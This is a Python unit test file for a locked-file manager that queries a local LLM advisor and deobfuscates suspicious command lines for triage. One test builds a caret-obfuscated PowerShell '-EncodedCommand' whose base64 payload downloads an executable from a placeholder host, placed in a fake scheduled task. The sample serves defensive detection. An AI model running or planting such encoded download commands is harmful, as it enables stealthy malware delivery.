"""Unit tests for optional local LLM locked-file advisor."""

from __future__ import annotations

import json
import unittest
import urllib.error
from unittest.mock import MagicMock, patch

from locked_file_manager import (
    build_locked_file_llm_payload,
    query_locked_file_ai_summary,
)
from locked_file_manager.ai_context import (
    deobfuscate_command_snippet,
    extract_triage_metadata,
    summarize_history_deltas,
)


class LockedFileAiAdvisorTests(unittest.TestCase):
    def test_returns_notice_without_network_when_unconfigured(self) -> None:
        with patch(
            "locked_file_manager.ai_advisor.urllib.request.urlopen"
        ) as m:
            out = query_locked_file_ai_summary({}, {}, "", "")
        m.assert_not_called()
        self.assertIn("설정 · AI", out)

    def test_queries_openai_compatible_endpoint_and_parses_response(
        self,
    ) -> None:
        diag = {
            "path": r"C:\Users\u\OneDrive\bad.exe",
            "exists": True,
            "sha256": "a" * 64,
            "causes": ["다른 프로그램이 사용 중"],
            "locking_processes": [{"pid": 100, "app_name": "OneDrive.exe"}],
        }
        trace = {
            "scan_status": "complete",
            "cloud_sync_hint": "OneDrive 동기화 폴더",
            "clues": [{"source": "cloud_sync", "location": "OneDrive"}],
            "errors": [],
        }
        payload = build_locked_file_llm_payload(diag, trace)
        self.assertEqual(payload["cloud_sync_hint"], "OneDrive 동기화 폴더")

        fake_resp = MagicMock()
        fake_resp.read.return_value = json.dumps(
            {"choices": [{"message": {"content": "1) OneDrive 동기화 중단"}}]}
        ).encode("utf-8")
        fake_resp.__enter__.return_value = fake_resp

        with patch(
            "locked_file_manager.ai_advisor.urllib.request.urlopen",
            return_value=fake_resp,
        ) as mock_open:
            out = query_locked_file_ai_summary(
                diag, trace, "http://127.0.0.1:11434/v1", "qwen", lang="ko"
            )

        self.assertIn("OneDrive 동기화 중단", out)
        req = mock_open.call_args[0][0]
        sent = json.loads(req.data.decode("utf-8"))
        self.assertIn("한국어로만", sent["messages"][0]["content"])

    def test_handles_connection_and_parse_errors_safely(self) -> None:
        with patch(
            "locked_file_manager.ai_advisor.urllib.request.urlopen",
            side_effect=urllib.error.URLError("offline"),
        ):
            err_net = query_locked_file_ai_summary(
                {}, {}, "http://127.0.0.1:11434/v1", "qwen"
            )
        self.assertIn("LLM 연결 실패", err_net)

        bad_resp = MagicMock()
        bad_resp.read.return_value = b"{not-json"
        bad_resp.__enter__.return_value = bad_resp
        with patch(
            "locked_file_manager.ai_advisor.urllib.request.urlopen",
            return_value=bad_resp,
        ):
            err_parse = query_locked_file_ai_summary(
                {}, {}, "http://127.0.0.1:11434/v1", "qwen"
            )
        self.assertIn("LLM 응답 파싱 실패", err_parse)

    def test_deobfuscates_caret_and_base64_and_builds_deltas(
        self,
    ) -> None:
        import base64

        cmd = "Invoke-WebRequest https://example.invalid/x.exe"
        b64 = base64.b64encode(cmd.encode("utf-16le")).decode("ascii")
        snippet = deobfuscate_command_snippet(
            f"p^o^wershell.exe -EncodedCommand {b64}"
        )
        self.assertIn("powershell.exe", snippet["caret_cleaned"])
        self.assertIn("https://example.invalid/x.exe", snippet["indicators"])

        clues = [
            {
                "source": "scheduled_task",
                "location": "\\Updater",
                "detail": f"powershell.exe -EncodedCommand {b64}",
            }
        ]
        history = [
            {
                "timestamp": "2026-12-19 19:10:00",
                "action": "quarantine",
                "status": "quarantined",
                "path": "C:\\Users\\u\\AppData\\Local\\Temp\\x.exe",
            },
            {
                "timestamp": "2026-12-19 19:00:00",
                "action": "delete",
                "status": "failed",
                "path": "C:\\Users\\u\\AppData\\Local\\Temp\\x.exe",
            },
        ]
        deltas = summarize_history_deltas(
            history, "C:\\Users\\u\\AppData\\Local\\Temp\\x.exe"
        )
        self.assertEqual(deltas["intervals_seconds"], [600])

        meta = extract_triage_metadata(
            "C:\\Users\\u\\AppData\\Local\\Temp\\x.exe",
            {"packer": {"likely_packed": True, "packer": "UPX"}},
        )
        self.assertIn("AppData/Temp", meta["location_class"])
        self.assertTrue(meta["likely_packed"])

        payload = build_locked_file_llm_payload(
            {"path": "C:\\Users\\u\\AppData\\Local\\Temp\\x.exe"},
            {"scan_status": "complete", "clues": clues, "errors": []},
            history=history,
            triage_report={"packer": {"likely_packed": True, "packer": "UPX"}},
        )
        self.assertEqual(len(payload["deobfuscated_clues"]), 1)
        self.assertEqual(
            payload["history_delta_summary"]["intervals_seconds"], [600]
        )


if __name__ == "__main__":
    unittest.main()
